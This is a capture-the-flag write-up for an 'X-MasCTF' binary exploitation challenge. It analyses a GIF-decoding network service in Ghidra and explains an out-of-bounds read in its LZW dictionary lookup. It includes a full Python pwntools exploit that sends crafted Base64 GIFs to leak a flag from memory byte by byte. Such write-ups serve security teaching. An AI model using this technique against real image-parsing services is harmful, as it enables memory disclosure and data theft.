+++
date = '2026-12-20'
draft = false
title = 'Gift'
categories = ["X-MasCTF", "binary exploitation"]
+++

### Checking the protections 

![alt](/Images/gift1.png)

We see that all the modern protections are turned on.

### Checking out the binary in ghidra:

![alt](/Images/gift2.png)

From the above code in ghidra we can see that the binary allocates a region of memory on the heap and then gets the runtime
address of the `puts` function and stores it in that memory region. It then opens the file "flag.txt" and stores its content right next to the previously stored `puts` address. If it fails to read the flag then it stores the string `flag-missing` there.

Moving on to the next part:

![alt](/Images/gift3.png)

we see that 2 regions of memory are allocated and are named as `suffix` and `prefix.` I will explain the importance of these in later parts. Then the code copies the `puts` address at an offset `suffix + 400` and copies the `flag` at `suffix + 416`. From these above snippets we can infer that the flag is already present in the runtime memory of the binary and we somehow need to read the flag from the memory.

Moving forward, the binary creates a TCP socket, binds it to the configured port and starts listening for incoming connections. It uses `fork()` to handle each incoming connection in a separate child process. The child process then reads the incoming data until it receives a newline, which marks the end of the input.

Moving on:
![alt](/Images/gift5.png)

The program then decodes the Base64 input character by character. Each character is converted into its corresponding 6-bit value, which is accumulated to reconstruct the original bytes. The decoded GIF data is stored in a global buffer(`gif.4`) for further processing. This means we have to send Base64-encoded GIF data to this binary.

![alt](/Images/gift4.png)

After Base64 decoding, the program validates the GIF header. It accepts both GIF89a and GIF87a formats and checks whether the decoded data is large enough to contain the declared global color table.If these checks fail, the program rejects the input with `bad gif`.

Next, after validating the GIF header and skipping the Global Color Table (if present), the program starts parsing GIF blocks.
In GIF format, `! (0x21)` identifies an extension block. The program skips these extension blocks by reading their sub-block lengths until it encounters a zero-length terminator. The code for that is here : 


![alt](/Images/gift6.png)

After that, the parser then checks for an image descriptor (`0x2C`), which marks the beginning of an image frame. It skips the 9-byte Image Descriptor fields and, if a Local Color Table is present, skips that as well. After that, it reads the LZW Minimum Code Size byte and proceeds to process the image data. GIF stores image data in LZW compressed format.

The program then extracts the compressed image data from its sub-blocks and concatenates them into a single `lzw` buffer. It continues reading sub-blocks until it encounters a zero-length terminator. Once the data is collected, the LZW decompression routine is initialized.

Once the program has extracted all image data the program initializes the LZW decoder. The code to initialize is here :

![alt](/Images/gift7.png)

In the above image : 
- `minCodeSize`: It is the number of bits needed to represent the initial set of pixel indices.
- `clearCode`: A special code that resets the LZW dictionary to its initial state.
- `initialCodeWidth`: The number of bits used to read each LZW code initially. It is minCodeSize + 1.
- `startDict`: The first code value available for a new dictionary entry. Initially, it is clearCode + 2.

Then the LZW decoding loop starts and it reads least-significant-bit first, as required by GIF's LZW format. It then handles special codes like Clear Code .
The program then proceeds with standard LZW decompression.It uses two arrays, `prefix` and `suffix`, to reconstruct dictionary entries. The prefix array stores the previous code in a dictionary entry, while the suffix array stores its final byte. The decoder follows prefix chains and collects suffix bytes to reconstruct the original sequence.

However, an edge case in the dictionary lookup logic leads to an out-of-bounds access. This is where the vulnerability lies.
The code tells everything : 

![alt](/Images/gift8.png)

The issue is that `gifDataOffset` is used to index both `prefix` and `suffix`, but the program checks if `gifDataOffset` is greater than or equal to `clearCode` but fails to validate the upperbound against the next available dictionary entry. This will basically allow me to index outside the initialized dictionary, resulting in an out of bounds read. And since we already know that `suffix` contains the flag we can just read it and print it using the out-of-bounds read vulnerability.

### Exploitation

Before sending data , we must know how LZW expects it. The GIF decoder expects LZW codes to be packed into a continuous bitstream rather than supplied as individual integers. Also, GIF stores these codes least-significant bit first. Therefore, we need a helper function to convert our chosen LZW codes into the correct byte representation.

```python
def pack_codes(codes, width=9):
    bits = 0
    nbits = 0
    out = bytearray()

    for code in codes:
        bits |= code << nbits
        nbits += width

        while nbits >= 8:
            out.append(bits & 0xff)
            bits >>= 8
            nbits -= 8

    if nbits:
        out.append(bits & 0xff)

    return bytes(out)
```

We are using a code width = 9 as we are going to set minimum code size to 8 bits and code width is one greater than the minimum code size. We are going to set minimum code size to 8 bits so that it will allow the decoder to use 256 possible literal values(0 - 255), with 256 reserved for Clear code and 257 for End of information. That means any code greater than 257 refers to a dictionary entry. By supplying a code such as 416, we can trigger the decoder's vulnerable dictionary lookup before that entry has been legitimately created.

Now that we can generate the LZW bitstream, we need to place it inside a valid GIF structure so that the server accepts and processes it. The `make_gif()` function constructs a minimal GIF89a image, inserts our compressed data into its image-data sub-block, and Base64-encodes the resulting GIF for submission.


```python
def make_gif(code):
    codes = [64, code]
    compressed = pack_codes(codes)

    gif = bytes.fromhex(
        "474946383961" # GIF89a
        "01000100" # Width and height: 1x1
        "800000" # Global color table (2 entries)
        "000000ffffff" # Black and white palette
        "2c0000000001000100" # Image descriptor: 1x1 at (0, 0)
        "00" # No local color table
        "08" # LZW minimum code size
    )

    # Append compressed data as a sub-block, followed by its terminator and GIF trailer.
    gif += bytes([len(compressed)]) + compressed
    gif += b"\x00\x3b"

    return base64.b64encode(gif)
```

The GIF header fields and image structure follow the GIF89a specification. To learn more about it and why the above values were used please refer to 
[GIF-89a](https://www.w3.org/Graphics/GIF/spec-gif89a.txt).

The `query()` function establishes a connection, sends our generated GIF payload, and collects the server's response.

```python
def query(code):
    with remote(HOST, PORT) as io:
        io.sendline(make_gif(code))
        return io.recvall()
```

The `leak_flag()` function automates the process of recovering the flag byte by byte. Since the flag is stored in the suffix array starting at offset 416, we iterate through dictionary indices beginning at that offset.
For each index, we send a request and extract the last byte from the server's hexadecimal output. We stop when we encounter a null byte, which marks the end of the flag. Finally, we convert the recovered bytes into a string and print the flag.


```python
def leak_flag():
    start = 416
    max_len = 256
    flag = bytearray()

    for code in range(start, start + max_len):
        response = query(code)
        byte = int(response.strip().splitlines()[-1][-2:], 16)

        if byte == 0:
            break

        flag.append(byte)

    print(flag.decode())
```

The entire code : 

```python
import base64
from pwn import *

HOST = "gift.samurai.nu"
PORT = 13370

def pack_codes(codes, width=9):
    bits = 0
    nbits = 0
    out = bytearray()

    for code in codes:
        bits |= code << nbits
        nbits += width

        while nbits >= 8:
            out.append(bits & 0xff)
            bits >>= 8
            nbits -= 8

    if nbits:
        out.append(bits & 0xff)

    return bytes(out)

def make_gif(code):
    codes = [64, code]
    compressed = pack_codes(codes)

    gif = bytes.fromhex(
        "474946383961" # GIF89a
        "01000100" # Width and height: 1x1
        "800000" # Global color table (2 entries)
        "000000ffffff" # Black and white palette
        "2c0000000001000100" # Image descriptor: 1x1 at (0, 0)
        "00" # No local color table
        "08" # LZW minimum code size
    )

    # Append compressed data as a sub-block, followed by its terminator and GIF trailer.
    gif += bytes([len(compressed)]) + compressed
    gif += b"\x00\x3b"

    return base64.b64encode(gif)

def query(code):
    with remote(HOST, PORT) as io:
        io.sendline(make_gif(code))
        return io.recvall()

def leak_flag():
    start = 416
    max_len = 256
    flag = bytearray()

    for code in range(start, start + max_len):
        response = query(code)
        byte = int(response.strip().splitlines()[-1][-2:], 16)

        if byte == 0:
            break

        flag.append(byte)

    print(flag.decode())

leak_flag()
```

Running the above gives us the flag : 

`O24{7h3_G!F7_7h47_k33p$_0n_l34k!nG}`
